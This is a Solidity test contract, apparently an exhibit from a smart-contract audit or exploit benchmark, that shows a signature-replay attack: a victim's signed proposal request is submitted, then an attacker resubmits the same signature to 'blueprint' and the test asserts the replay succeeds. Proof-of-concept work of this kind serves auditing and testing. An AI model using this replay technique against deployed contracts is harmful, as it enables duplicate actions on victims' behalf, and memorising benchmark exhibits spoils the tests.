// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_102_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("test-project");
        string memory base64RecParam = "base64RecParam";
        string memory serverURL = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Victim submits through a private relay (direct call, no public mempool exposure)
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, base64RecParam, serverURL, sig);

        // Attacker attempts to replay the same signature after execution
        vm.prank(attacker);
        (bool success, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequestWithSig(bytes32,string,string,bytes)",
                pid, base64RecParam, serverURL, sig
            )
        );
        // Harmful outcome: replay should succeed and create a duplicate project/request
        assertTrue(success, "replay failed");
    }
}
